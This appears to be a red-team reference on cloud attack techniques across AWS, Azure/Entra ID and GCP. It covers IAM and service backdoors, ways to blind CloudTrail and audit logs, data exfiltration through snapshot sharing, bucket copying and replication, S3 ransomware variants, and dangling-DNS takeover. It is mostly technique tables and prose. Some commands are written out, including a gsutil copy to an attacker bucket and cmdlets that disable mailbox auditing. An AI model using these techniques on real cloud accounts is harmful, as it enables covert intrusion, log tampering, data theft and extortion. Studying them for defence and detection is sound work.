# Persistence, Defense Evasion, and Data Exfiltration

## Table of Contents
1. [AWS Persistence Techniques](#aws-persistence)
2. [Azure/Entra ID Persistence](#azure-persistence)
3. [AWS Defense Evasion](#aws-evasion)
4. [Azure Defense Evasion](#azure-evasion)
5. [Data Exfiltration Techniques](#exfiltration)
6. [S3 Ransomware — Five Variants](#s3-ransomware)
7. [DNS and Network Attacks](#dns-network)

---

## AWS Persistence Techniques

### IAM-Based Persistence

| Technique | Permission | Mechanism | Stealth |
|---|---|---|---|
| Access Key Injection | `iam:CreateAccessKey` | New keys on existing user | Medium — visible in IAM |
| Backdoor User Creation | `iam:CreateUser` + `iam:AttachUserPolicy` | New admin user | Low — visible in IAM |
| Trust Policy Backdoor | `iam:UpdateAssumeRolePolicy` | Cross-account trust to attacker | High — subtle policy change |
| STS GetFederationToken | IAM user keys + `sts:GetFederationToken` | Temp creds survive key disable | High — no IAM artifact |
| IAM Roles Anywhere | `rolesanywhere:CreateTrustAnchor` | Attacker CA enables external role assumption | High — rarely monitored |
| NotAction Policy Abuse | IAM policy management | `NotAction` grants everything except listed actions | Very High — hard to audit |

### Service-Based Persistence

| Technique | Permission | Mechanism |
|---|---|---|
| Lambda Resource Policy Backdoor | `lambda:AddPermission` | External account can invoke function |
| Lambda Layer Extension | Layer management | Poisoned libraries persist across code updates |
| EventBridge Rule | `events:PutRule` | Trigger on specific API calls → execute Lambda |
| S3 Event Notification | `s3:PutBucketNotification` | Trigger Lambda on bucket events |
| CloudFormation StackSets | `cloudformation:CreateStackSet` | Deploy across regions/accounts |
| EC2 Reverse SSH via SSM | SSM access | Background reverse tunnel using built-in tooling |
| CodePipeline Webhook | Pipeline modification | Inject into CI/CD pipeline |

### AWSDoor Tool (RiskInsight/Wavestone)
Automates multiple persistence techniques:
- CloudTrail S3 lifecycle rule deployment (shadow log deletion)
- Lambda layer injection for persistent code execution
- NotAction policy creation for hard-to-detect broad access
- Credential exfiltration via multiple channels

### JavaGhost Threat Actor (2024-2025)
Evolved techniques: create IAM roles with cross-account trust → use `GetFederationToken` for console access → enable all 13 disabled AWS regions to evade regional security controls.

---

## Azure/Entra ID Persistence

### Restricted Administrative Units (Datadog, 2024-2025)
Place backdoor account in a **restricted management Administrative Unit** where tenant-level Global Administrators cannot modify, delete, or reset its password. Combined with hidden membership AUs → **undeletable backdoor account with invisible administrative power.**

### Application/SP Credential Injection
Add new client secrets (expiration up to year 2299!) to existing Entra ID applications. Once the SP has `Directory.ReadWrite.All` with tenant-wide admin consent → autonomous persistent access.

### Federation Backdoor
AADInternals `ConvertTo-AADIntBackdoor` → adds attacker-controlled federated domain → any-user impersonation indefinitely. Survives password resets and MFA changes.

---

## GCP Persistence Techniques

### Service Account Key Injection
`iam.serviceAccountKeys.create` → download JSON key → persistent auth. Keys have NO expiration by
default. Visible in IAM console but easily lost among legitimate keys. Red Canary (2025) found that
fixing this in existing environments causes severe disruption.

### HMAC Key Creation — The Unauditable Credential (Vectra AI/Kat Traxler)
`storage.hmacKeys.create` creates S3-interop credentials tied to a SA. Critical evasion properties:
**no admin API exists to list all HMAC keys across a project**. HMAC key creation by user accounts
is **not logged in audit logs**. Keys persist indefinitely. Even if the SA key is rotated, the
HMAC key remains valid. This is the most persistent and least detectable GCP credential type.

### Cloud Shell Backdoor
Modify `$HOME/.bashrc` or `$HOME/.customize_environment` → executes every Cloud Shell login.
Home dir persists 120 days. **Completely invisible to org security monitoring** — no centralized
logs, can't list Cloud Shell instances, no network monitoring. `.customize_environment` is
especially dangerous: runs at every Cloud Shell startup, all TCP ports are open outbound, and
the script can download and execute arbitrary payloads from the internet.

### SA IAM Policy Backdoor
Grant `roles/iam.serviceAccountTokenCreator` to attacker on target SA. Subtle single binding change.
Detection: `google.iam.admin.v1.SetIAMPolicy` in Admin Audit Logs. Stratus Red Team provides
emulation: `gcp.persistence.backdoor-service-account-policy`.

### OAuth Token/Credential Theft
Steal `$HOME/.config/gcloud/` and `$HOME/.gsutil/credstore2` → refresh tokens remain valid until
explicitly revoked, survive password changes.

### SA Self-Key-Creation Evasion (Red Canary, 2025)
When a SA creates a new key for itself and the original key is deleted, the new key remains valid
because the derived access token persists independently. Credential revocation does not immediately
take effect — the window between revocation and actual invalidation allows continued access.

### Cloud Function Timer Trigger
Deploy function with Cloud Scheduler → periodic execution with SA permissions for C2 or cred refresh.

### Compute Startup Script Backdoor
Modify `startup-script` in instance or project metadata → runs as root on every boot.
Project-level startup script runs on all new VMs. **Audit logs do NOT log startup script content**
(Praetorian) — only the metadata modification event is visible, not what the script does.

### External User Invitation
`resourcemanager.projects.setIamPolicy` → grant attacker's personal Google account direct project
access. If org policy `iam.allowedPolicyMemberDomains` is not set, any Gmail address works.

### Org Policy Manipulation
`orgpolicy.policy.set` → disable `iam.allowedPolicyMemberDomains`, `iam.disableServiceAccountKeyCreation`,
`compute.requireShieldedVm` → weaken security posture persistently.

### Deployment Manager Persistent Backdoor
Create Deployment Manager deployment that maintains IAM bindings → even if binding is manually removed,
next deployment update restores it (IaC drift).

---

## GCP Defense Evasion

### Audit Log Structure
Admin Activity logs are always on, cannot be disabled — this is GCP's advantage over AWS/Azure.
However, **Data Access logs are OFF by default** for all services except BigQuery. Without them:
`storage.objects.get`, `bigquery.tables.getData`, secrets access, and similar read operations are
completely invisible.

### GCS Forensic Indistinguishability (Mitiga)
All GCS file access operations are logged as a single `objects.get` event — download, copy, metadata
read, and preview are forensically indistinguishable. Even with `detailedAuditLoggingMode` enabled,
you cannot differentiate between a user previewing a file and a bulk exfiltration operation. This is
a fundamental forensic limitation of GCP storage logging.

### IAM Log Delays
IAM audit logs can take **1 hour to 1 day** to appear in Cloud Logging. GCS usage logs use CSV
format (not JSON), requiring custom parsers and are delivered to a designated bucket with significant
delay. Real-time detection of IAM changes is unreliable.

### Evasion Techniques
- Ensure Data Access logs aren't enabled → all data reads invisible
- Modify log sinks → redirect to attacker destination or null
- Cloud Shell operations → no centralized monitoring at all
- SA impersonation → on permission-denied reads, caller identity may be redacted
- Exploit lack of VPC Flow Logs in certain configurations
- HMAC keys → unauditable credential creation (see persistence section)
- Serial port C2 channel → `getSerialPortOutput()` API enables bidirectional data transfer
  from VMs as a control plane operation that bypasses network firewalls entirely (Mitiga)

### Additional Azure Persistence

| Technique | Mechanism |
|---|---|
| New App Registration + Secret | Hidden SP with permissions |
| Additional credential on existing SP | Password/certificate on existing service principal |
| Custom RBAC Role | Create role with needed perms, assign to controlled principal |
| Automation Account Runbook | Scheduled scripts with managed identity |
| Logic App HTTP Trigger | Always-on endpoint with managed identity |
| Function App Timer Trigger | Scheduled code execution with managed identity |
| DevOps Service Connection | Persistent subscription access from CI/CD |
| Management Group assignment | Survives subscription-level cleanup |
| Management Group RBAC | Tenant-wide role assignment inherits to ALL subscriptions |
| B2B Guest User | External user with role assignments |
| Federated Identity Credential | OIDC federation from external IdP to SP |
| Illicit Consent Grant (SlashID) | OAuth app with broad permissions via user consent |

---

## AWS Defense Evasion

### CloudTrail Evasion Hierarchy (Least to Most Detectable)

**1. Event Selector Manipulation (Stealthiest)**
`PutEventSelectors` → set `includeManagementEvents: false` or `readWriteType: ReadOnly`. Trail appears active but stops logging write events. Only the PutEventSelectors call itself is logged.

**2. S3 Lifecycle Shadow Deletes**
Deploy lifecycle policies on CloudTrail S3 bucket → objects automatically expire/delete without generating `DeleteObject` events. Logs appear to simply "disappear."

**3. Policy Whitespace Padding**
Pad IAM policy documents to 102,401-131,072 characters → CloudTrail logs `requestParameters too large` with `omitted: true` → actual policy content is hidden from investigators.

**4. StopLogging / DeleteTrail (Least Stealthy)**
Direct trail disable/deletion. GuardDuty alerts immediately. Use only for smash-and-grab operations.

### GuardDuty Bypass Evolution

**SneakyEndpoints (Classic Bypass):** Route stolen EC2 credentials through VPC Endpoints on attacker infrastructure → avoid `InstanceCredentialExfiltration.OutsideAWS` finding. **Becoming unreliable** — GuardDuty expanded monitoring to 26+ services by mid-2025.

**User-Agent Manipulation:** GuardDuty triggers PenTest findings based on Kali/Parrot User-Agent strings. Changing UA avoids this specific detection class.

**DNS over HTTPS:** Evade network-level DNS monitoring by routing queries through DoH.

**Region Enablement Evasion (JavaGhost):** Enable disabled AWS regions (13 opt-in regions) → deploy resources where security monitoring may not exist.

**Organization Departure:** `organizations:LeaveOrganization` → strips centralized SCPs, removes visibility from management account.

### CloudTrail Blind Spots
Some AWS actions are NOT logged in CloudTrail by default:
- S3 data events (require explicit data event logging)
- Lambda invocation events (require data event logging)
- DynamoDB data events
- KMS data events (can be high volume)
- Some newer services may have gaps

---

## Azure Defense Evasion

### Structural Logging Limitations
Azure logging has inherent gaps attackers exploit:
- **Ingestion delays:** Events can take minutes to hours to appear in Log Analytics
- **Service outages:** Logging infrastructure itself can fail
- **Undocumented operations:** Some API calls may not generate audit events
- **Token-based access:** Direct API calls with stolen tokens may bypass some audit points

### Specific Evasion Techniques
- `Set-AdminAuditLogConfig` → disable Exchange audit logging at scale
- `Set-Mailbox -AuditEnabled $false` → targeted mailbox stealth
- Actor Token vulnerability (2025) → zero log entries for impersonation
- Diagnostic Settings deletion → remove log forwarding
- Activity Log retention manipulation → reduce retention period

---

## Data Exfiltration Techniques

### AWS Exfiltration

**EBS Snapshot Sharing** — `ec2:ModifySnapshotAttribute` → share full disk image to attacker account. Contains all data including credentials, keys, databases.

**S3 Replication** — `s3:PutReplicationConfiguration` → replicate bucket contents to attacker-controlled bucket. Creates logging gap when data events aren't monitored on the source.

**S3 Server Access Logs as Covert Channel** — Encode data in request parameters (key names, User-Agent headers) → logged even for denied requests → bypasses IAM data perimeter conditions.

**RDS Snapshot Sharing** — `rds:ModifyDBSnapshotAttribute` → share database snapshot to attacker account.

**AMI Sharing** — `ec2:ModifyImageAttribute` → share machine images containing sensitive data or credentials.

**Lambda Invoke to External** — Lambda function makes HTTPS calls to attacker-controlled endpoints carrying exfiltrated data.

### Azure Exfiltration

**Storage Account Key Theft** — `listKeys` API → shared key provides full storage account access → download everything.

**SAS Token Generation** — Generate long-lived Shared Access Signatures for persistent data access.

**Public Container Brute-Force** — MicroBurst `Invoke-EnumerateAzureBlobs` to discover publicly accessible containers.

**Blob Storage as C2** — Malware polls for command blobs via HEAD/GET requests that blend with legitimate Azure traffic.

### GCP Exfiltration

**GCS Bucket Exfil** — `gsutil -m cp -r gs://target-bucket/ gs://attacker-bucket/` if attacker has
storage.objects.get. Cross-project copy if org policy `storage.restrictCrossProjectDataTransfer` not set.

**BigQuery Exfil** — `bq extract` to attacker-controlled GCS bucket or `bq cp` to attacker project dataset.
BigQuery Data Access logs must be explicitly enabled — off by default. Million-row exports invisible without them.

**Compute Disk Snapshot Sharing** — `gcloud compute snapshots create` → share to external project → mount
and read offline. Bypasses all network controls. Viewer + `compute.snapshots.create` sufficient.

**Cloud SQL Export** — `gcloud sql export sql` to attacker-controlled GCS bucket. Requires `cloudsql.instances.export`
which is included in Editor role. Export is logged but not alerted by default.

**Pub/Sub Message Siphoning** — Create additional subscription on target topic → messages delivered to both
legitimate consumer and attacker subscription. If attacker has `pubsub.subscriptions.create` on the topic.

**DWD-Based Exfil** — SA with Domain-Wide Delegation → impersonate users → Gmail API `messages.list` + `messages.get`
→ bulk email exfiltration. Drive API `files.list` + `files.get` → bulk document exfiltration. No MFA, no user-visible
login event. Appears as service account activity in Workspace Admin logs, not user activity.

**Detection gaps:** GCP Data Access audit logs are OFF by default for most services. Without explicitly enabling
them, storage reads, BigQuery queries, and Pub/Sub consumption are invisible. Admin Activity logs (always on)
capture management operations but not data plane activity.

---

## S3 Ransomware — Five Variants (Trend Micro, 2025)

### Variant 1: SSE-KMS Default Key
Schedule KMS key deletion (7-day minimum) → re-encrypt objects with the key → after deletion, data is permanently unrecoverable.

### Variant 2: SSE-C (Codefinger — January 2025)
Re-encrypt S3 objects using Server-Side Encryption with Customer-Provided Keys. AWS does NOT store the key — only logs an irreversible HMAC. Combined with 7-day lifecycle deletion policies → **permanently unrecoverable data.** Most dangerous variant.

Rhino Security Labs demonstrated SSE-KMS cross-account variant: **100GB (~2000 files) encrypted in under 2 minutes.**

### Variant 3: Exfiltrate-and-Delete (Bling Libra)
Download all bucket contents → delete originals → demand ransom for return. Traditional ransomware pattern applied to cloud storage.

### Variant 4: Imported Key Material (BYOK)
Import attacker-controlled key material to KMS → encrypt with imported key → delete key material → data locked.

### Variant 5: External Key Store (XKS)
Use external key store integration to encrypt with keys controlled by attacker infrastructure.

---

## DNS and Network Attacks

### Subdomain Takeover via Dangling DNS
Organization deletes cloud resource (S3, CloudFront, Azure Web App) but forgets DNS record → attacker claims the resource.

**Vulnerable AWS services:** S3 (bucket name in CNAME), CloudFront (.cloudfront.net), Elastic Beanstalk, EC2 public IPs, API Gateway custom domains.

**Vulnerable Azure services:** Azure Websites (.azurewebsites.net), Cloud Services (.cloudapp.net), Traffic Manager, Azure Front Door, Azure CDN.

### Route53 NS Record Takeover (Form3 Research)
Discovered NS record subdomain takeover technique **bypassing Route53's dangling delegation protection** by creating a zone for the parent domain rather than the subdomain directly.

### Network-Level Exploitation
- VPC peering with overly permissive route tables
- Security groups with 0.0.0.0/0 on sensitive ports
- IPv6 bypass when controls only apply to IPv4
- Missing egress restrictions → data exfil paths
- VPC endpoint abuse for credential exfiltration
